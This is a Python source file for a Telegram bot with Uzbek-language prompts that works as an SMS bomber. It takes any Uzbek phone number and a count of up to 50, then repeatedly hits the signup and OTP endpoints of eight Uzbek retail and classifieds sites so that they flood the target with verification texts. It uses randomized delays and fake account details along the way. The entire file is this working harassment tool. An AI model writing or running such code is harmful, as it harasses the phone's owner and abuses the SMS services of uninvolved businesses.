from aiogram import Router, types, F
from aiogram.fsm.context import FSMContext
from keyboards.inline import back_button, main_menu
from states.user_states import SMSState
import httpx
import asyncio
import random
from config import (
    SMS_API_URL1, SMS_API_URL2, SMS_API_URL3, SMS_API_URL5,
    SMS_API_URL6, SMS_API_URL9, SMS_API_URL10, SMS_API_URL12, CALL_API_URL1
)

router = Router()

@router.callback_query(F.data == "send_sms")
async def ask_phone(callback: types.CallbackQuery, state: FSMContext):
    await callback.message.edit_text("📩 SMS yuborish uchun telefon raqamingizni kiriting:\nMasalan: +998901234567", reply_markup=back_button)
    await state.set_state(SMSState.phone)

@router.message(SMSState.phone)
async def check_phone(msg: types.Message, state: FSMContext):
    phone = msg.text.strip()
    if not (phone.startswith("+998") and phone[1:].isdigit() and len(phone) == 13):
        await msg.answer("❌ Telefon raqam formati noto‘g‘ri! Iltimos, +998901234567 ko‘rinishida kiriting.", reply_markup=back_button)
        return
    await state.update_data(phone=phone)  
    await msg.answer("Nechta SMS yuborilsin? (Maksimal 50 ta):")
    await state.set_state(SMSState.sms_count)

@router.message(SMSState.sms_count)
async def check_count(msg: types.Message, state: FSMContext):
    if not msg.text.isdigit():
        await msg.answer("❌ Iltimos, faqat raqam kiriting. Masalan: 3")
        return

    count = int(msg.text)
    if count > 50 or count < 1:
        await msg.answer("❌ 1 dan 50 gacha SMS yuborish mumkin.")
        return

    data = await state.get_data()
    phone = data['phone']             # +998 bilan
    phone_no_plus = phone[1:]         # 998 bilan

    await msg.answer(f"⏳ SMS yuborilmoqda...")

    success = 0
    total_requests = 0
    
    # Define all API endpoints with their respective payloads and headers
    api_endpoints = [
        # 1. 100k.uz
        {
            'url': SMS_API_URL9,
            'json': {"phone": phone},
            'headers': {
                'Content-Type': 'application/json',
                'Accept': 'application/json',
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            },
            'name': '100k.uz'
        },
        # 2. online-bozor.uz
        {
            'url': SMS_API_URL2,
            'json': {"phone_number": phone},
            'headers': {
                'Content-Type': 'application/json',
                'Accept': 'application/json'
            },
            'name': 'Online Bozor'
        },
        # 3. uybozortv.uz
        {
            'url': SMS_API_URL3,
            'json': {
                "user_name": "User" + str(random.randint(1000, 9999)),
                "user_phone_number": phone_no_plus,
                "user_password": str(random.randint(10000000, 99999999))
            },
            'headers': {
                'Content-Type': 'application/json',
                'Accept': 'application/json'
            },
            'name': 'UyBozor TV'
        },
        # 4. mediapark.uz
        {
            'url': SMS_API_URL6,
            'json': {
                "language": "uz",
                "role_id": "06d63125-e7a2-4616-afa4-cd50ee3ac33d",
                "source": "web",
                "username": phone
            },
            'headers': {
                'Content-Type': 'application/json',
                'Accept': 'application/json'
            },
            'name': 'MediaPark'
        },
        # 5. soff.uz
        {
            'url': SMS_API_URL10,
            'json': {"phone_or_email": phone, "role": "customer"},
            'headers': {
                'Content-Type': 'application/json',
                'Accept': 'application/json'
            },
            'name': 'Soff.uz'
        },
        # 6. oqtepalavash.uz
        {
            'url': SMS_API_URL12,
            'json': {"phone": phone},
            'headers': {
                'Content-Type': 'application/json',
                'Accept': 'application/json'
            },
            'name': 'Oqtepa Lavash'
        },
        # 7. alifshop.uz
        {
            'url': SMS_API_URL5,
            'json': {
                "phone": phone_no_plus,
                "device": {
                    "type": "web",
                    "name": "Web Client",
                    "version": "1.0"
                }
            },
            'headers': {
                'Content-Type': 'application/json',
                'Accept': 'application/json',
                'Service-Token': 'service-token-alifshop'
            },
            'name': 'AlifShop'
        },
        # 8. uybor.uz
        {
            'url': SMS_API_URL1,
            'json': {"phone": phone},
            'headers': {
                'Content-Type': 'application/json',
                'Accept': 'application/json'
            },
            'name': 'UyBor.uz'
        }
    ]

    try:
        async with httpx.AsyncClient(timeout=10.0) as client:
            # Jami so'rovlar soni (APIlar soni * count)
            total_requests = len(api_endpoints) * count
            current_request = 0
            
            # Bosh xabar
            progress_msg = await msg.answer(
                f"🔄 Har bir API uchun {count} ta so'rov yuborilmoqda...\n"
                f"Jami: {total_requests} ta so'rov"
            )
            
            # Har bir API uchun alohida so'rovlar yuboramiz
            for api in api_endpoints:
                api_name = api.get('name', 'Noma\'lum API')
                await progress_msg.edit_text(
                    f"🔄 {api_name} ga so'rovlar yuborilmoqda...\n"
                    f"1/{count} ta"
                )
                
                # Har bir API uchun alohida count marta so'rov
                for i in range(count):
                    try:
                        # Tasodifiy kutish vaqti (0.3-1.0 soniya)
                        await asyncio.sleep(0.3 + random.random() * 0.7)
                        
                        # So'rov yuborish
                        response = await client.post(
                            api['url'],
                            json=api.get('json'),
                            headers=api.get('headers', {})
                        )
                        
                        # Javobni tekshirish
                        if response.status_code in [200, 201, 204]:
                            success += 1
                            print(f"✅ {api_name} orqali {i+1}/{count} - Muvaffaqiyatli")
                        else:
                            print(f"❌ {api_name} - {i+1}/{count} - Xatolik: {response.status_code}")
                        
                        # Progress yangilash
                        current_request += 1
                        progress = (current_request / total_requests) * 100
                        
                        if (i + 1) % 5 == 0 or (i + 1) == count:
                            try:
                                await progress_msg.edit_text(
                                    f"🔄 {api_name}\n"
                                    f"{i+1}/{count} ta so'rov yuborildi\n"
                                    f"Umumiy progress: {progress:.1f}%"
                                )
                            except:
                                pass
                        
                    except Exception as e:
                        error_msg = str(e)[:100]
                        print(f"⚠️ {api_name} da xatolik: {error_msg}")
                        continue
            
            # Final progress update
            try:
                await progress_msg.edit_text(
                    f"✅ {total_requests} ta SMS yuborish yakunlandi!"
                )
            except:
                pass
                    
    except Exception as e:
        print(f"⚠️ Umumiy xatolik: {str(e)}")

    await msg.answer(f"✅ {success} ta SMS {phone} raqamiga yuborildi.")
    await state.clear()




@router.callback_query(lambda c: c.data == "main_menu")
async def back_to_main_menu(callback: types.CallbackQuery, state: FSMContext):
    await state.clear()
    await callback.message.edit_text(
        "👋 Xush kelibsiz! Quyidagilardan birini tanlang:",
        reply_markup=main_menu
    )
